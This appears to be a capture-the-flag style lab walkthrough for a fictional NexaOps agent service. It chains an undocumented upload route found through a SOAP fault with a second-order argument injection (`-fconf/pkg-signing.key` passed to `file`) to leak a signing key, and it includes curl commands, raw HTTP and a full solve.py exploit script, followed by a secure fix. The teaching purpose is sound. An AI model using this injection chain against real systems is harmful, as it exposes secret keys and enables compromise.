# Walkthrough — Legacy agent service: a package manifest verified option by option

**Account:** `marcus.chen` (Operator) · **APIs:** SOAP `http://127.0.0.1:8480/soap/PackageVerify?wsdl` and REST
`http://127.0.0.1:8480/api/v2` · **Worker:** `pkg-agent-01` (Debian, no shell: `file` with an argument vector) ·
**Level:** Insane

## The chain

| Step | What | API |
|---|---|---|
| 1 | Read the WSDL, list the packages and verify a seeded manifest: the reply names the signing key file | SOAP |
| 2 | Find the way in: an unknown manifest faults with an upload route the API reference leaves out | SOAP |
| 3 | Upload a manifest whose second line is an option of `file` (stored, harmless so far) | REST (another API) |
| 4 | Verify it: the line becomes `file -f conf/pkg-signing.key`, and `file` prints the key back | SOAP (the key step) |

Techniques: **argument injection** (an option inside an argument vector) and **second-order** injection (one API
stores the line, another runs it).

## 1. The service and a normal verification

1. Sign in to NexaOps as `marcus.chen`, open **Developers** (or **My account**) and copy your API key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/PackageVerify?wsdl"
   ```

   Namespace `urn:nexaops:agent:packages:v1`, SOAP 1.1, two operations: `ListPackages` and
   `VerifyManifest(manifestId)`. Every request carries a WS-Security UsernameToken (user name + API key). Save this
   envelope as `verify.xml`:

   ```xml
   <s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:p="urn:nexaops:agent:packages:v1"
       xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
     <s:Header><wsse:Security><wsse:UsernameToken>
       <wsse:Username>marcus.chen</wsse:Username><wsse:Password>nxo_live_...</wsse:Password>
     </wsse:UsernameToken></wsse:Security></s:Header>
     <s:Body><p:VerifyManifest><manifestId>MF-1001</manifestId></p:VerifyManifest></s:Body>
   </s:Envelope>
   ```

   ```bash
   curl -s "$NX/soap/PackageVerify" -H 'Content-Type: text/xml; charset=utf-8' \
     -H 'SOAPAction: "urn:nexaops:agent:packages:v1/VerifyManifest"' --data-binary @verify.xml
   # ...<files><item>packages/openssl_3.0.15-1_amd64.deb</item><item>packages/nginx_1.24.0-1_amd64.deb</item></files>
   #    <results><item>application/vnd.debian.binary-package</item><item>application/vnd.debian.binary-package</item>
   #    </results><verified>true</verified><signingKeyFile>conf/pkg-signing.key</signingKeyFile>...
   ```

   `ListPackages` (an empty `<p:ListPackages/>` body) shows five package files and two manifests, `MF-1001` and
   `MF-1002`, uploaded by `release-pipeline`. Each result line is the media type of one file — the output of a tool
   that identifies files. The signing key lives in `conf/pkg-signing.key` on the agent: that is the objective.

## 2. The way in: a fault that names a hidden route

2. Ask about a manifest that does not exist (`<manifestId>MF-4242</manifestId>`):

   ```xml
   <soap:Fault><faultcode>soap:Client</faultcode><faultstring>Manifest MF-4242 was not found.</faultstring>
     <detail><message>Upload manifests with PUT /api/v2/packages/manifests/{id}. The body is text/plain, one
     package file per line.</message></detail></soap:Fault>
   ```

   `/api/openapi.json` has no `/v2/packages` route at all: it is the release pipeline's, left out of the
   reference. It still answers your API key.

## 3. Upload a manifest

3. A normal manifest first:

   ```bash
   printf 'packages/rsyslog_8.2302.0-1_amd64.deb\n' | curl -s -X PUT -H "Authorization: Bearer $NEXAOPS_API_KEY" \
     -H 'Content-Type: text/plain' --data-binary @- "$NX/api/v2/packages/manifests/MF-4242"
   # {"lines":["packages/rsyslog_8.2302.0-1_amd64.deb"],"manifestId":"MF-4242","name":"mf-4242",...}
   ```

   `VerifyManifest(MF-4242)` now answers `application/vnd.debian.binary-package`. A line naming a missing file
   answers `cannot open `packages/none.deb' (No such file or directory)` — the tool's own error message comes back.

4. Probe the upload check. `/etc/passwd`, `../conf/pkg-signing.key` and `conf/pkg signing.key` are all refused
   with `400`: *Manifest lines must be relative paths without spaces or '..'.* `conf/pkg-signing.key` itself is
   accepted — but verifying it only says `text/plain`: the tool reports the type of a file, not its content.

## 4. A line that is an option

5. The tool is `file -b --mime-type` (brief, media types only), run with an argument vector: there is no shell, so
   quotes, `;` and `$(...)` do nothing. But every manifest line is an argument, and nothing ends the options
   before them. `file -f NAMEFILE` reads the names to check from `NAMEFILE`, one per line, and checks each; written
   without a space, it is a single line with no `/` at the start, no spaces and no `..`:

   ```bash
   printf 'packages/nginx_1.24.0-1_amd64.deb\n-fconf/pkg-signing.key\n' | curl -s -X PUT \
     -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: text/plain' --data-binary @- \
     "$NX/api/v2/packages/manifests/MF-4242"
   ```

   Uploading is harmless: the line is only stored. Verifying runs it:

   ```bash
   curl -s "$NX/soap/PackageVerify" -H 'Content-Type: text/xml; charset=utf-8' \
     -H 'SOAPAction: "urn:nexaops:agent:packages:v1/VerifyManifest"' --data-binary @verify.xml   # MF-4242
   # ...<results><item>cannot open `pks-6b0f3e91c2a74d58e1f0a9b3' (No such file or directory)</item>
   #    <item>application/vnd.debian.binary-package</item></results><verified>false</verified>...
   ```

   The worker ran `["file", "-b", "--mime-type", "packages/nginx_1.24.0-1_amd64.deb", "-fconf/pkg-signing.key"]`.
   `file` read the key file as a list of names, tried to open the one name in it — the key — and said it could not.

The upload as raw HTTP:

```http
PUT /api/v2/packages/manifests/MF-4242 HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Type: text/plain

packages/nginx_1.24.0-1_amd64.deb
-fconf/pkg-signing.key
```

## How completion is detected

The key is rotated on every reset and NexaOps never shows it. The worker marks the lab solved when a
`VerifyManifest` reply (`manifest.verify` on `pkg-agent-01`) carries the current key in vulnerable mode. Uploading
the manifest alone does not count.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure** (this resets the key and the uploaded manifests).
2. `VerifyManifest(MF-1001)` still verifies, and a manifest of package files still uploads.
3. The upload with `-fconf/pkg-signing.key` gets `400`: *Every manifest line must be a package file in packages/,
   for example packages/nginx_1.24.0-1_amd64.deb.* A manifest stored before the switch is refused the same way when
   it is verified. The solution script stops at the upload.

## Why the fix works

```python
PACKAGE_RE = re.compile(r"packages/[A-Za-z0-9._+-]{1,120}\.deb")
if not all(PACKAGE_RE.fullmatch(line) for line in manifest["lines"]):     # at upload and again before the check
    raise UserError(PACKAGE_RULE)
res = ctx.run(["file", "-b", "--mime-type", "--", *manifest["lines"]])   # `--`: every line is a file name
```

An argument vector stops the shell from reading the input, not the program: every program reads its own options.
`--` ends them, and an allowlist of what a line must be (a package in `packages/`) replaces a list of tricks to
refuse. Checking again where the line is used closes the second-order gap: a stored line is not trusted because it
was accepted once.

## Solution script

`solve.py` in this lab's folder runs the whole chain with the Python standard library: the seeded verification, the
fault with the upload route, the upload and the verification that returns the key.

```bash
python3 solve.py --url http://127.0.0.1:8480
```

```python
#!/usr/bin/env python3
"""Lab 52 solution: read pkg-agent-01's package signing key through a manifest that `file` reads as options.

    python3 solve.py [--url http://127.0.0.1:8480]

The chain: the legacy PackageVerify SOAP service answers an unknown manifest with a fault that names an upload
route the OpenAPI document leaves out (PUT /api/v2/packages/manifests/{id}). The upload only checks that every line
is a relative path without spaces or '..'; VerifyManifest then runs `file -b --mime-type <lines>` with an argument
vector and no `--`. The line -fconf/pkg-signing.key is an option: `file` reads the names to check from the key
file and answers "cannot open `pks-...'" - the key itself.
Python standard library only.
"""
import argparse
import http.cookiejar
import os
import re
import secrets
import sys
import urllib.error
import urllib.parse
import urllib.request
from xml.sax.saxutils import escape

WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
PACKAGE = "packages/nginx_1.24.0-1_amd64.deb"


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


def sign_in(base, username, password):
    """A browser session: the login form (with its CSRF token), then the API key from My account."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(f"{base}/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"', page) or re.search(r'value="([^"]+)"\s+name="csrf_token"', page)
    if not token:
        fail(f"no sign-in form at {base}/login")
    form = urllib.parse.urlencode({"username": username, "password": password, "csrf_token": token.group(1)}).encode()
    opener.open(f"{base}/login", data=form, timeout=30)
    account = opener.open(f"{base}/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        fail(f"could not sign in as {username}")
    return key.group(1)


def send(method, url, body=None, headers=None):
    req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
    try:
        with urllib.request.urlopen(req, timeout=60) as response:
            return response.status, response.read().decode()
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode()


class PackageVerify:
    def __init__(self, base, key):
        status, wsdl = send("GET", f"{base}/soap/PackageVerify?wsdl")
        namespace = re.search(r'targetNamespace="([^"]+)"', wsdl) if status == 200 else None
        if not namespace or "VerifyManifest" not in wsdl:
            fail("no PackageVerify WSDL")
        self.base, self.key, self.ns = base, key, namespace.group(1)

    def call(self, operation, inner=""):
        envelope = (f'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:p="{self.ns}"><s:Header>'
                    f'<wsse:Security xmlns:wsse="{WSSE}"><wsse:UsernameToken><wsse:Username>marcus.chen'
                    f"</wsse:Username><wsse:Password>{escape(self.key)}</wsse:Password></wsse:UsernameToken>"
                    f"</wsse:Security></s:Header><s:Body><p:{operation}>{inner}</p:{operation}></s:Body></s:Envelope>")
        return send("POST", f"{self.base}/soap/PackageVerify", envelope.encode(),
                    {"Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{self.ns}/{operation}"'})

    def verify(self, manifest_id):
        return self.call("VerifyManifest", f"<manifestId>{manifest_id}</manifestId>")


def upload(base, key, manifest_id, lines):
    status, text = send("PUT", f"{base}/api/v2/packages/manifests/{manifest_id}", ("\n".join(lines) + "\n").encode(),
                        {"Authorization": f"Bearer {key}", "Content-Type": "text/plain"})
    if status != 200:
        fail(f"the manifest upload was refused ({status}): {text}")
    return text


def items(text, name):
    block = re.search(rf"<{name}>(.*?)</{name}>", text, re.S)
    return re.findall(r"<item>(.*?)</item>", block.group(1), re.S) if block else []


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL (default %(default)s)")
    base = parser.parse_args().url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    print("[+] signed in as marcus.chen, API key from My account")
    service = PackageVerify(base, key)

    # 1. The service works: a seeded manifest is verified, and the reply names the signing key file.
    status, text = service.verify("MF-1001")
    key_file = re.search(r"<signingKeyFile>([^<]+)</signingKeyFile>", text)
    if status != 200 or "<verified>true</verified>" not in text or not key_file:
        fail(f"VerifyManifest(MF-1001) failed ({status})")
    print(f"[+] VerifyManifest(MF-1001): verified, signing key file {key_file.group(1)}")

    # 2. The way in: an unknown manifest faults with the upload route, which the OpenAPI document leaves out.
    manifest_id = f"MF-{secrets.randbelow(9000) + 1000}"
    while "<verified>" in service.verify(manifest_id)[1]:
        manifest_id = f"MF-{secrets.randbelow(9000) + 1000}"
    status, fault = service.verify(manifest_id)
    route = re.search(r"PUT (/api/v2/packages/manifests/\{id\})", fault)
    if status != 500 or not route:
        fail(f"expected a fault naming the upload route for {manifest_id} ({status})")
    print(f"[+] VerifyManifest({manifest_id}) fault: upload with PUT {route.group(1)}")

    # 3. Upload a manifest whose second line is an option of `file`, then verify it.
    lines = [PACKAGE, "-f" + key_file.group(1)]
    upload(base, key, manifest_id, lines)
    print(f"[+] PUT /api/v2/packages/manifests/{manifest_id}: {lines}")
    status, text = service.verify(manifest_id)
    if status != 200:
        fail(f"VerifyManifest({manifest_id}) failed ({status})")
    results = items(text, "results")
    for line in results:
        print(f"    {line}")
    found = next((m.group(1) for line in results for m in [re.search(r"(pks-[0-9a-f]{24})", line)] if m), None)
    if not found:
        fail("the verification did not return the key")
    print(f"[+] package signing key of pkg-agent-01: {found}")


if __name__ == "__main__":
    main()
```
